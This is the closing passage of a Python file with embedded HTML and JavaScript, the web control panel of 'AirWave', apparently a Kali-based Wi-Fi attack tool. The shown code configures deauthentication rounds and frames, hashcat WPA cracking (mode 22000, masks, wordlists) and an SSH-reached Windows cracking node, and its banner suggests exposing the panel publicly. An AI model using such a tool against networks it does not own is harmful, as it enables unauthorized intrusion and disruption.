  document.getElementById('attack-log').innerHTML = '';
  if (attackPoller) clearInterval(attackPoller);
  attackPoller = setInterval(pollAttack, 1500);
}

// ---- 配置 ----
function applyMaskPreset() {
  const sel = document.getElementById('cfg-mask-preset');
  if (sel.value) document.getElementById('cfg-mask').value = sel.value;
}

async function loadConfig() {
  const r = await fetch('/api/config');
  const c = await r.json();
  document.getElementById('cfg-host').value = c.windows_host || '';
  document.getElementById('cfg-port').value = c.windows_port || 22;
  document.getElementById('cfg-user').value = c.windows_user || '';
  document.getElementById('cfg-password').value = c.windows_password || '';
  document.getElementById('cfg-hashcat').value = c.hashcat_path || '';
  document.getElementById('cfg-scan').value = c.scan_duration || 20;
  document.getElementById('cfg-refresh').value = c.scan_refresh || 2;
  document.getElementById('cfg-continuous').checked = c.scan_continuous || false;
  document.getElementById('cfg-rounds').value = c.deauth_rounds || 3;
  document.getElementById('cfg-frames').value = c.deauth_frames || 10;
  document.getElementById('cfg-wait').value = c.deauth_wait || 18;
  document.getElementById('cfg-mode').value = c.hashcat_mode || '22000';
  document.getElementById('cfg-mask').value = c.hashcat_mask || '';
  document.getElementById('cfg-workload').value = c.hashcat_workload || 2;
  document.getElementById('cfg-device').value = (c.hashcat_device === 0 ? 0 : (c.hashcat_device || 2));
  document.getElementById('cfg-wordlist').value = c.wordlist_dir || '';
  document.getElementById('cfg-force').checked = c.hashcat_force !== false;
}

async function saveConfig() {
  const cfg = {
    windows_host: document.getElementById('cfg-host').value,
    windows_port: parseInt(document.getElementById('cfg-port').value) || 22,
    windows_user: document.getElementById('cfg-user').value,
    windows_password: document.getElementById('cfg-password').value,
    hashcat_path: document.getElementById('cfg-hashcat').value,
    scan_duration: parseInt(document.getElementById('cfg-scan').value) || 45,
    scan_refresh: parseInt(document.getElementById('cfg-refresh').value) || 2,
    scan_continuous: document.getElementById('cfg-continuous').checked,
    deauth_rounds: parseInt(document.getElementById('cfg-rounds').value) || 3,
    deauth_frames: parseInt(document.getElementById('cfg-frames').value) || 10,
    deauth_wait: parseInt(document.getElementById('cfg-wait').value) || 18,
    hashcat_mode: document.getElementById('cfg-mode').value,
    hashcat_mask: document.getElementById('cfg-mask').value,
    hashcat_workload: parseInt(document.getElementById('cfg-workload').value) || 2,
    hashcat_device: parseInt(document.getElementById('cfg-device').value) || 2,
    hashcat_force: document.getElementById('cfg-force').checked,
    wordlist_dir: document.getElementById('cfg-wordlist').value,
  };
  await fetch('/api/config', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(cfg)
  });
  const s = document.getElementById('cfg-saved');
  s.style.display = 'inline';
  setTimeout(() => s.style.display = 'none', 2000);
}

async function testWorker() {
  const cfg = {
    windows_host: document.getElementById('cfg-host').value,
    windows_port: parseInt(document.getElementById('cfg-port').value) || 22,
    windows_user: document.getElementById('cfg-user').value,
    windows_password: document.getElementById('cfg-password').value,
    hashcat_path: document.getElementById('cfg-hashcat').value,
    scan_duration: parseInt(document.getElementById('cfg-scan').value) || 45,
    scan_refresh: parseInt(document.getElementById('cfg-refresh').value) || 2,
    deauth_rounds: parseInt(document.getElementById('cfg-rounds').value) || 3,
    deauth_frames: parseInt(document.getElementById('cfg-frames').value) || 10,
    deauth_wait: parseInt(document.getElementById('cfg-wait').value) || 18,
    hashcat_mode: document.getElementById('cfg-mode').value,
    hashcat_mask: document.getElementById('cfg-mask').value,
  };

  const btn = document.getElementById('test-btn');
  const resultDiv = document.getElementById('test-result');
  const statusDiv = document.getElementById('test-status');
  const stepsDiv = document.getElementById('test-steps');

  btn.disabled = true;
  btn.innerHTML = '<span class="spinner"></span> 测试中...';
  resultDiv.style.display = 'block';
  statusDiv.className = 'status-box status-running';
  statusDiv.innerHTML = '<span class="spinner"></span> 正在测试计算节点...';
  stepsDiv.innerHTML = '';

  try {
    const r = await fetch('/api/worker/test', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify(cfg)
    });
    const data = await r.json();

    if (data.ok) {
      statusDiv.className = 'status-box status-success';
      statusDiv.innerHTML = '✓ 计算节点测试全部通过，可以正常使用';
    } else {
      statusDiv.className = 'status-box status-failed';
      statusDiv.innerHTML = '✗ 测试未通过，请检查下方失败项';
    }

    if (data.results && data.results.length) {
      let html = '<table><thead><tr><th>检测项</th><th>状态</th><th>详情</th></tr></thead><tbody>';
      data.results.forEach(step => {
        const badge = step.ok
          ? '<span class="badge badge-green">通过</span>'
          : '<span class="badge badge-red">失败</span>';
        html += `<tr>
          <td style="font-weight:500">${escapeHtml(step.name)}</td>
          <td>${badge}</td>
          <td style="color:var(--text2);font-size:12px">${escapeHtml(step.detail || '')}</td>
        </tr>`;
      });
      html += '</tbody></table>';
      stepsDiv.innerHTML = html;
    }
  } catch (e) {
    statusDiv.className = 'status-box status-failed';
    statusDiv.textContent = '请求失败: ' + e.message;
  }

  btn.disabled = false;
  btn.textContent = '测试连接';
}

// 初始化
loadConfig();
</script>
</body>
</html>
"""

if __name__ == "__main__":
    import uvicorn
    print("=" * 55)
    print("  AirWave v0.6.10 已启动")
    print("  Kali 本地:  http://127.0.0.1:8000")
    print("  局域网访问: http://<Kali-IP>:8000")
    print("  公网访问:   路由器映射 8000 端口 -> Kali")
    print("=" * 55)
    uvicorn.run(app, host="0.0.0.0", port=8000)



